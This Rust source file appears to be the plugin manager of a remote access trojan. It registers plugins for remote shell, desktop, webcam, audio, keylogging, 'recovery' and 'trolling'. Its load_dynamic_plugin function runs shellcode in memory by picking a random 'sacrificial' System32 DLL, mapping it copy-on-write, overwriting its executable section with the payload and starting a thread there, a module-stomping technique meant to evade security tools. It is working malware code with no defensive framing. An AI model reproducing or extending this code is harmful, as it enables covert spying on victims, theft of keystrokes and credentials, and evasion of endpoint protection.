use anyhow::Result;
use async_trait::async_trait;
use shared::protocol::response::{ClientResponse, ResponseStatus};
use std::ffi::c_void;
use std::sync::Arc;
use tokio::sync::mpsc;

pub type MessageHandler = extern "C" fn(action_id: u16, data: *const u8, len: usize);

pub struct HostState {
    pub response_sender: mpsc::Sender<ClientResponse>,
    pub handlers: std::sync::RwLock<std::collections::HashMap<u16, MessageHandler>>,
    pub shutdown_flag: std::sync::atomic::AtomicBool,
}

/// Concept of what the C/C++ shellcode would receive
#[repr(C)]
pub struct HostInterface {
    pub state: *mut c_void,
    pub send_response:
        extern "C" fn(state: *mut c_void, plugin_id: u16, data: *const u8, len: usize),
    pub log_info: extern "C" fn(state: *mut c_void, msg: *const std::ffi::c_char),
    pub register_message_handler:
        extern "C" fn(state: *mut c_void, plugin_id: u16, handler: MessageHandler),
    pub is_shutdown_requested: extern "C" fn(state: *mut c_void) -> bool,
}

extern "C" fn impl_send_response(state: *mut c_void, plugin_id: u16, data: *const u8, len: usize) {
    if state.is_null() {
        return;
    }

    let mut payload: Option<Vec<u8>> = None;
    let payload_result = microseh::try_seh(|| {
        if !data.is_null() && len > 0 {
            payload = Some(unsafe { std::slice::from_raw_parts(data, len) }.to_vec());
        }
    });

    match payload_result {
        Ok(_) => {
            let host_state = unsafe { &*(state as *const HostState) };
            let response = ClientResponse {
                origin_plugin_id: plugin_id,
                status: ResponseStatus::Success,
                message: None,
                data: payload,
            };

            if let Err(e) = host_state.response_sender.try_send(response) {
                tracing::warn!("Failed to send dynamic plugin response: {}", e);
            }
        }
        Err(e) => {
            tracing::error!("Hardware Exception caught during send_response for plugin {}: {:?}", plugin_id, e);
        }
    }
}

extern "C" fn impl_log_info(_state: *mut c_void, msg: *const std::ffi::c_char) {
    if msg.is_null() {
        return;
    }
    
    let mut log_msg: Option<String> = None;
    let msg_result = microseh::try_seh(|| {
        if let Ok(m) = unsafe { std::ffi::CStr::from_ptr(msg) }.to_str() {
            log_msg = Some(m.to_string());
        }
    });

    match msg_result {
        Ok(_) => {
            if let Some(m) = log_msg {
                tracing::info!("[Plugin] {}", m);
            } else {
                tracing::warn!("Failed to convert log message to string.");
            }
        }
        Err(e) => {
            tracing::error!("Hardware Exception caught during log_info: {:?}", e);
        }
    }
}

extern "C" fn impl_register_message_handler(
    state: *mut c_void,
    plugin_id: u16,
    handler: MessageHandler,
) {
    if state.is_null() {
        return;
    }
    let host_state = unsafe { &*(state as *const HostState) };

    if let Ok(mut handlers) = host_state.handlers.write() {
        tracing::info!(
            "Registered dynamic message handler for plugin ID {}",
            plugin_id
        );
        handlers.insert(plugin_id, handler);
    }
}

extern "C" fn impl_is_shutdown_requested(state: *mut c_void) -> bool {
    if state.is_null() {
        return true; // Safety default
    }
    let host_state = unsafe { &*(state as *const HostState) };
    host_state.shutdown_flag.load(std::sync::atomic::Ordering::Relaxed)
}

/// The base trait for all remote administration plugins.
#[async_trait]
pub trait Plugin: Send + Sync {
    /// The numeric ID of the plugin used for fast routing over the network.
    fn id(&self) -> u16;

    /// The name of the plugin, e.g., "sysinfo", "shell"
    fn name(&self) -> &'static str;

    /// Handle an incoming message specifically for this plugin
    async fn handle_message(&self, action_id: u16, payload: &[u8]) -> Result<Option<Vec<u8>>>;
}

pub struct StreamingState {
    pub shell: std::sync::atomic::AtomicBool,
    pub desktop: std::sync::atomic::AtomicBool,
    pub audio: std::sync::atomic::AtomicBool,
    pub webcam: std::sync::atomic::AtomicBool,
    pub chat: std::sync::atomic::AtomicBool,
    pub bench: std::sync::atomic::AtomicBool,
    pub keylogger: std::sync::atomic::AtomicBool,
}

impl Default for StreamingState {
    fn default() -> Self {
        Self::new()
    }
}

impl StreamingState {
    #[must_use]
    pub fn new() -> Self {
        Self {
            shell: std::sync::atomic::AtomicBool::new(false),
            desktop: std::sync::atomic::AtomicBool::new(false),
            audio: std::sync::atomic::AtomicBool::new(false),
            webcam: std::sync::atomic::AtomicBool::new(false),
            chat: std::sync::atomic::AtomicBool::new(false),
            bench: std::sync::atomic::AtomicBool::new(false),
            keylogger: std::sync::atomic::AtomicBool::new(false),
        }
    }

    pub fn is_active(&self) -> bool {
        self.shell.load(std::sync::atomic::Ordering::SeqCst)
            || self.desktop.load(std::sync::atomic::Ordering::SeqCst)
            || self.audio.load(std::sync::atomic::Ordering::SeqCst)
            || self.webcam.load(std::sync::atomic::Ordering::SeqCst)
            || self.chat.load(std::sync::atomic::Ordering::SeqCst)
            || self.bench.load(std::sync::atomic::Ordering::SeqCst)
            || self.keylogger.load(std::sync::atomic::Ordering::SeqCst)
    }
}

pub struct PluginManager {
    plugins: std::collections::HashMap<u16, Box<dyn Plugin>>,
    dynamic_wrappers: std::collections::HashMap<u16, DynamicPluginWrapper>,
    host_state: Arc<HostState>,
    streaming_active: Arc<StreamingState>,
}

impl PluginManager {
    #[must_use]
    pub fn new(response_sender: mpsc::Sender<ClientResponse>) -> Self {
        Self {
            plugins: std::collections::HashMap::new(),
            dynamic_wrappers: std::collections::HashMap::new(),
            host_state: Arc::new(HostState {
                response_sender,
                handlers: std::sync::RwLock::new(std::collections::HashMap::new()),
                shutdown_flag: std::sync::atomic::AtomicBool::new(false),
            }),
            streaming_active: Arc::new(StreamingState::new()),
        }
    }

    pub fn register(&mut self, plugin: Box<dyn Plugin>) {
        tracing::info!("Registered plugin: {} (ID: {})", plugin.name(), plugin.id());
        self.plugins.insert(plugin.id(), plugin);
    }

    pub async fn dispatch(
        &self,
        plugin_id: u16,
        action_id: u16,
        payload: &[u8],
    ) -> Result<Option<Vec<u8>>> {
        if let Some(plugin) = self.plugins.get(&plugin_id) {
            plugin.handle_message(action_id, payload).await
        } else {
            // Check if dynamic plugin registered a handler
            let handler_opt = {
                let lock = self.host_state.handlers.read().unwrap_or_else(|e| e.into_inner());
                lock.get(&plugin_id).copied()
            };

            if let Some(handler) = handler_opt {
                handler(action_id, payload.as_ptr(), payload.len());
                // Dynamic plugins use send_response asynchronously, so we return None here
                Ok(None)
            } else {
                tracing::warn!(
                    "Plugin ID '{}' not found in static or dynamic handlers",
                    plugin_id
                );
                Ok(None)
            }
        }
    }

    /// Returns a cloneable reference to the streaming flag.
    #[must_use]
    pub fn streaming_flag(&self) -> Arc<StreamingState> {
        self.streaming_active.clone()
    }

    /// Check if any streaming plugin (e.g. remote desktop) is currently active.
    #[must_use]
    pub fn is_streaming_active(&self) -> bool {
        self.streaming_active.is_active()
    }

    /// Dynamically load a plugin from memory (sRDI / PIC shellcode)
    #[cfg(windows)]
    pub fn load_dynamic_plugin(
        &mut self,
        id: u16,
        name: &'static str,
        payload: &[u8],
    ) -> Result<()> {
        use windows::Win32::Foundation::{HANDLE, CloseHandle, GENERIC_READ};
        use windows::Win32::Storage::FileSystem::{CreateFileA, FILE_SHARE_READ, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL};
        use windows::Win32::System::Memory::{
            CreateFileMappingA, MapViewOfFile, UnmapViewOfFile, PAGE_EXECUTE_WRITECOPY, FILE_MAP_COPY, FILE_MAP_EXECUTE,
            VirtualQuery, MEMORY_BASIC_INFORMATION, PAGE_EXECUTE_READ, PAGE_PROTECTION_FLAGS, MEMORY_MAPPED_VIEW_ADDRESS
        };
        use windows::Win32::System::Threading::CreateThread;
        
        const SEC_IMAGE: u32 = 0x1000000;

        tracing::info!(
            "Starting COW Section Mapping execution for plugin: {} (ID: {})",
            name,
            id
        );

        unsafe {
            let size = payload.len();

            let mut selected_dll_name = String::from("xpsservices.dll");
            
            // Dynamically search for a candidate DLL in System32
            if let Ok(system32) = std::fs::read_dir("C:\\Windows\\System32") {
                let mut candidates = Vec::new();
                for entry in system32.flatten() {
                    let path = entry.path();
                    if let Some(ext) = path.extension()
                        && ext.to_string_lossy().eq_ignore_ascii_case("dll")
                            && let Ok(metadata) = entry.metadata() {
                                let file_size = metadata.len() as usize;
                                // Need something significantly larger than the payload, but not massive (e.g. < 15MB)
                                if file_size > size * 2 && file_size < 15_000_000
                                    && let Some(name) = path.file_name() {
                                        candidates.push(name.to_string_lossy().to_string());
                                    }
                            }
                }
                
                if !candidates.is_empty() {
                    let time_now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap_or_default().as_millis() as usize;
                    let idx = (time_now + id as usize) % candidates.len();
                    selected_dll_name = candidates[idx].clone();
                }
            }

            tracing::info!("Selected sacrificial DLL for COW stomping: {}", selected_dll_name);
            let full_path = format!("C:\\Windows\\System32\\{}\0", selected_dll_name);
            let pcstr_dll_name = windows::core::PCSTR(full_path.as_ptr());

            let h_file = CreateFileA(
                pcstr_dll_name,
                GENERIC_READ.0,
                FILE_SHARE_READ,
                None,
                OPEN_EXISTING,
                FILE_ATTRIBUTE_NORMAL,
                HANDLE::default()
            );

            let h_file = h_file.map_err(|e| anyhow::anyhow!("CreateFileA failed on sacrificial DLL: {:?}", e))?;

            let protect = PAGE_PROTECTION_FLAGS(PAGE_EXECUTE_WRITECOPY.0 | SEC_IMAGE);
            let h_map = CreateFileMappingA(h_file, None, protect, 0, 0, None);
            let _ = CloseHandle(h_file);

            let h_map = h_map.map_err(|e| anyhow::anyhow!("CreateFileMappingA failed: {:?}", e))?;

            let addr = MapViewOfFile(h_map, FILE_MAP_COPY | FILE_MAP_EXECUTE, 0, 0, 0);
            let _ = CloseHandle(h_map);

            if addr.Value.is_null() {
                return Err(anyhow::anyhow!("MapViewOfFile failed"));
            }

            let addr_ptr = addr.Value;
            let mut target_addr: *mut c_void = std::ptr::null_mut();
            let mut current_addr = addr_ptr as usize;

            loop {
                let mut mbi = MEMORY_BASIC_INFORMATION::default();
                let vq_res = VirtualQuery(
                    Some(current_addr as *const c_void),
                    &mut mbi,
                    std::mem::size_of::<MEMORY_BASIC_INFORMATION>(),
                );

                if vq_res == 0 || mbi.AllocationBase != addr_ptr {
                    break;
                }

                if (mbi.Protect == PAGE_EXECUTE_READ || mbi.Protect == PAGE_EXECUTE_WRITECOPY) && mbi.RegionSize >= size {
                    target_addr = mbi.BaseAddress;
                    break;
                }

                current_addr += mbi.RegionSize;
            }

            if target_addr.is_null() {
                let _ = UnmapViewOfFile(MEMORY_MAPPED_VIEW_ADDRESS { Value: addr_ptr });
                return Err(anyhow::anyhow!("Could not find a suitable executable region in mapped DLL"));
            }

            // Write payload directly via COW - no VirtualProtect needed!
            std::ptr::copy_nonoverlapping(payload.as_ptr(), target_addr.cast::<u8>(), size);

            let state_ptr = Arc::into_raw(self.host_state.clone()) as *mut c_void;
            let host_interface = Box::new(HostInterface {
                state: state_ptr,
                send_response: impl_send_response,
                log_info: impl_log_info,
                register_message_handler: impl_register_message_handler,
                is_shutdown_requested: impl_is_shutdown_requested,
            });
            let interface_ptr = Box::into_raw(host_interface);

            type ThreadStartRoutine = unsafe extern "system" fn(*mut c_void) -> u32;
            let entry_point: ThreadStartRoutine = std::mem::transmute(target_addr);

            let thread_handle = CreateThread(
                None,
                0,
                Some(entry_point),
                Some(interface_ptr as *const c_void),
                windows::Win32::System::Threading::THREAD_CREATION_FLAGS(0),
                None,
            );

            if let Ok(handle) = thread_handle {
                tracing::info!(
                    "Successfully mapped and executed PIC plugin '{}' via COW at {:?}",
                    name,
                    target_addr
                );
                self.dynamic_wrappers.insert(
                    id,
                    DynamicPluginWrapper {
                        base_address: addr_ptr,
                        interface_ptr,
                        state_ptr,
                        thread_handle: handle,
                    },
                );
                Ok(())
            } else {
                let _ = UnmapViewOfFile(MEMORY_MAPPED_VIEW_ADDRESS { Value: addr_ptr });
                let _ = Box::from_raw(interface_ptr);
                let _ = Arc::from_raw(state_ptr as *const HostState);
                Err(anyhow::anyhow!("CreateThread failed"))
            }
        }
    }

    #[cfg(not(windows))]
    pub fn load_dynamic_plugin(
        &mut self,
        _id: u16,
        _name: &'static str,
        _payload: &[u8],
    ) -> Result<()> {
        tracing::warn!("In-memory PIC execution is currently only supported on Windows.");
        Err(anyhow::anyhow!("Unsupported OS for dynamic plugin loading"))
    }
}

/// A wrapper around a dynamically loaded plugin
pub struct DynamicPluginWrapper {
    pub base_address: *mut std::ffi::c_void,
    pub interface_ptr: *mut HostInterface,
    pub state_ptr: *mut std::ffi::c_void,
    #[cfg(windows)]
    pub thread_handle: windows::Win32::Foundation::HANDLE,
}

impl Drop for DynamicPluginWrapper {
    fn drop(&mut self) {
        #[cfg(windows)]
        let thread_exited = unsafe {
            use windows::Win32::Foundation::{CloseHandle, WAIT_OBJECT_0};
            use windows::Win32::System::Threading::WaitForSingleObject;
            use windows::Win32::System::Memory::{UnmapViewOfFile, MEMORY_MAPPED_VIEW_ADDRESS};

            if !self.state_ptr.is_null() {
                let host_state = &*(self.state_ptr as *const HostState);
                host_state.shutdown_flag.store(true, std::sync::atomic::Ordering::SeqCst);
            }

            // Wait up to 5 seconds for the plugin thread to exit before freeing its memory.
            const TIMEOUT_MS: u32 = 5_000;
            let wait_result = WaitForSingleObject(self.thread_handle, TIMEOUT_MS);
            let exited = wait_result == WAIT_OBJECT_0;

            if exited {
                let _ = CloseHandle(self.thread_handle);
                let _ = UnmapViewOfFile(MEMORY_MAPPED_VIEW_ADDRESS { Value: self.base_address });
            } else {
                tracing::error!(
                    "Dynamic plugin thread did not exit within {}ms — leaking resources to prevent Use-After-Free crash",
                    TIMEOUT_MS
                );
                let _ = CloseHandle(self.thread_handle);
            }
            exited
        };

        #[cfg(not(windows))]
        let thread_exited = true;

        if thread_exited {
            unsafe {
                if !self.interface_ptr.is_null() {
                    let _ = Box::from_raw(self.interface_ptr);
                }
                if !self.state_ptr.is_null() {
                    let _ = Arc::from_raw(self.state_ptr as *const HostState);
                }
            }
        }
    }
}

unsafe impl Send for DynamicPluginWrapper {}
unsafe impl Sync for DynamicPluginWrapper {}

// ---------------------------------------------------------
// Example implementation of a default plugin
// ---------------------------------------------------------

pub struct SystemInfoPlugin;

impl Default for SystemInfoPlugin {
    fn default() -> Self {
        Self::new()
    }
}

impl SystemInfoPlugin {
    #[must_use]
    pub fn new() -> Self {
        Self
    }
}

#[async_trait]
impl Plugin for SystemInfoPlugin {
    fn id(&self) -> u16 {
        1
    }

    fn name(&self) -> &'static str {
        "sysinfo"
    }

    async fn handle_message(&self, _action_id: u16, _payload: &[u8]) -> Result<Option<Vec<u8>>> {
        tracing::info!("Gathering system info...");

        let mut info = std::collections::HashMap::new();
        info.insert("os".to_string(), std::env::consts::OS.to_string());
        info.insert("arch".to_string(), std::env::consts::ARCH.to_string());

        let encoded = serde_json::to_vec(&info)?;
        Ok(Some(encoded))
    }
}

pub mod shell;
pub use shell::ShellPlugin;

pub mod filemanager;
pub use filemanager::FileManagerPlugin;

#[cfg(windows)]
pub mod dxgi_capture;

pub mod remotedesktop;
pub use remotedesktop::RemoteDesktopPlugin;

pub mod avnc;

pub mod taskmanager;
pub use taskmanager::TaskManagerPlugin;

pub mod audio;
pub use audio::AudioPlugin;

pub mod webcam;
pub use webcam::WebcamPlugin;

pub mod clipboard;
pub mod registry;

pub use clipboard::ClipboardPlugin;
pub use registry::RegistryPlugin;

pub mod misc;
pub use misc::MiscPlugin;

pub mod chat;
pub use chat::ChatPlugin;

pub mod env;
pub use env::EnvPlugin;

pub mod recovery;
pub use recovery::RecoveryPlugin;

pub mod network_bench;
pub use network_bench::NetworkBenchPlugin;

pub mod trolling;
pub use trolling::TrollPlugin;

pub mod keylogger;
pub use keylogger::KeyloggerPlugin;

pub mod assembly;
pub use assembly::AssemblyPlugin;

#[cfg(test)]
mod tests;
